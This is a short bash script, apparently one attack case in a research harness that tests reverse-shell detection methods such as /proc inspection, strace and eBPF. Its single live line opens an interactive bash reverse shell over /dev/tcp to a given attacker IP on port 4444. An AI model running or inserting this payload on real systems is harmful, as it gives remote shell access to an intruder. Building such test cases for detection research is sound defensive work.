#!/bin/bash
# ============================================================================
# attacks/a1_dup2.sh  --  A1: Direct Bash /dev/tcp reverse shell
#
# The simplest possible reverse shell: bash's built-in /dev/tcp pseudo-device
# redirects FDs 0/1/2 straight onto a TCP socket to the listener.
# No external binaries (nc/socat) are executed -> invisible to execve-based
# detection, but the socket FD is trivially visible in /proc/<pid>/fd (D1)
# and the connect() syscall is visible to strace (D2) / eBPF (D5).
#
# Usage: a1_dup2.sh <ATTACKER_IP>   (port 4444, plain TCP)
# NOTE: This script must NOT hardcode any payload command ("echo ...").
#       The benign verification command is injected by Listener.py only.
# ============================================================================
IP="${1:?Usage: a1_dup2.sh <ATTACKER_IP>}"
PORT="${2:-4444}"

exec bash -i >& "/dev/tcp/${IP}/${PORT}" 0>&1
